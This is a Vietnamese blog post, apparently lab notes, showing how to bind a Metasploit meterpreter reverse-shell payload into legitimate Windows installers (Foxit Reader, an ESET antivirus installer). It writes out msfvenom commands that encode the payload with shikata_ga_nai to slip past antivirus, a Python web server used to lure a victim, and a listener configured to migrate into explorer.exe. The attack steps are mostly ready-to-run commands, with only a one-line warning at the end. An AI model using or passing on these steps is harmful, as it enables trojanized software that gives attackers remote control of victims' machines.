---
title: "LAB EC3 - Đóng gói Virus vào trong Software Hợp Pháp để tạo kết nối vĩnh viễn"
date: 2021-06-15
category: "LEGAL-HACKING"
excerpt: "Cài cấm mã độc vào file applications chính hãng."
draft: false
---14 Tháng Sáu 2021

2:27 CH

Cài cấm mã độc vào file applications chính hãng.

msfvenom --help

Đầu tiên download file trên chính hãng ví dụ là Foxit\_reder.

msfvenom -p windows/meterpreter/reverse\_tcp LHOST=10.0.2.15 LPORT=1115 --platform windows -a x86 -f exe -x /root/Desktop/khoa/Foxit\_reder.exe -k -o /root/Desktop/khoa/Foxit\_reder.exe

Kiểm tra:

file /root/Desktop/khoa/Foxit\_reder.exe

chạy python3 server để lấy link:

cd/Desktop/khoa

python3 -m http.server 8000

Tạo handler

msfconsole -q

use exploit/multi/handler

set payload windows/x64/meterpreter/reverse\_tcp

set LHOST 10.0.2.15

set LPORT 1115

Set thêm auto run Script để tự động khởi chạy shell

 set AutoRunScript 'post/windows/manage/migrate NAME=explorer.exe SPAWN=false'

exploit

Trong bài lab này chúng ta tạo backdoor đóng gói vào file applications, cục thể chúng ta đóng gói chung với phần mềm antivius eset\_nod32.exe luôn nhe. Nghe có vẽ ngon nhỉ.

B1: Đầu tiên chúng ta download file antivirus về.

![](/images/lab-ec3-dong-goi-virus-vao-trong-software-hop-phap-de-tao-ket-noi-vinh-vien-image-18.png)

![](/images/lab-ec3-dong-goi-virus-vao-trong-software-hop-phap-de-tao-ket-noi-vinh-vien-image-19.png)

Chúng ta lưu chúng ở Desktop thư mục khoa nhe.

B2: Mở terminal lên chạy shell tạo backdoor và mã hóa backdoor luôn để có thể qua mặc được antivirus.

┌──(root💀kali)-\[~\]

└─# msfvenom -p windows/meterpreter/reverse\_tcp LHOST=10.0.2.15 LPORT=1111 --platform windows -a x86 -f exe -o /root/Desktop/khoa/eset\_nod32.exe -e x86/shikata\_ga\_nai -i 4 -k -x /root/Desktop/khoa/eset\_nod32\_antivirus\_live\_installer.exe

![](/images/lab-ec3-dong-goi-virus-vao-trong-software-hop-phap-de-tao-ket-noi-vinh-vien-image-20.png)

File đã tạo xong chúng ta kiểm tra lại nhé:

\# file /root/Desktop/khoa/eset\_nod32.exe    

![](/images/lab-ec3-dong-goi-virus-vao-trong-software-hop-phap-de-tao-ket-noi-vinh-vien-image-21.png)

Tiếp theo chúng ta tạo web python để dụ nạn nhân vào.

\# cd /root/Desktop/khoa

┌──(root💀kali)-\[~/Desktop/khoa\] └─# python3 -m http.server 8081

![](/images/lab-ec3-dong-goi-virus-vao-trong-software-hop-phap-de-tao-ket-noi-vinh-vien-image-22.png)

Đã tạo xong web python3.

Tiếp theo tạo kênh lắng nghe handler, mở một terminal mới

\# msfdb init  

\# msfconsole -q

msf6 > use exploit/multi/handler msf6 exploit(multi/handler) > options

![](/images/lab-ec3-dong-goi-virus-vao-trong-software-hop-phap-de-tao-ket-noi-vinh-vien-image-23.png)

Set các điều kiện cần:

msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse\_tcp

payload => windows/meterpreter/reverse\_tcp

msf6 exploit(multi/handler) > set LPORT 1111

msf6 exploit(multi/handler) > set LHOST 10.0.2.15

![](/images/lab-ec3-dong-goi-virus-vao-trong-software-hop-phap-de-tao-ket-noi-vinh-vien-image-24.png)

![](/images/lab-ec3-dong-goi-virus-vao-trong-software-hop-phap-de-tao-ket-noi-vinh-vien-image-25.png)

msf6 exploit(multi/handler) > exploit

![](/images/lab-ec3-dong-goi-virus-vao-trong-software-hop-phap-de-tao-ket-noi-vinh-vien-image-26.png)

Kênh lắng nghe đã được bật. Trên máy meta3 mở trình vào link download file antivirus về cài đặt nhé:

![](/images/lab-ec3-dong-goi-virus-vao-trong-software-hop-phap-de-tao-ket-noi-vinh-vien-image-27.png)

![](/images/lab-ec3-dong-goi-virus-vao-trong-software-hop-phap-de-tao-ket-noi-vinh-vien-image-28.png)

![](/images/lab-ec3-dong-goi-virus-vao-trong-software-hop-phap-de-tao-ket-noi-vinh-vien-image-29.png)

Các kỹ thuật encoder hết sức nguy hiểm chúng ta cần đề phòng application nhé.
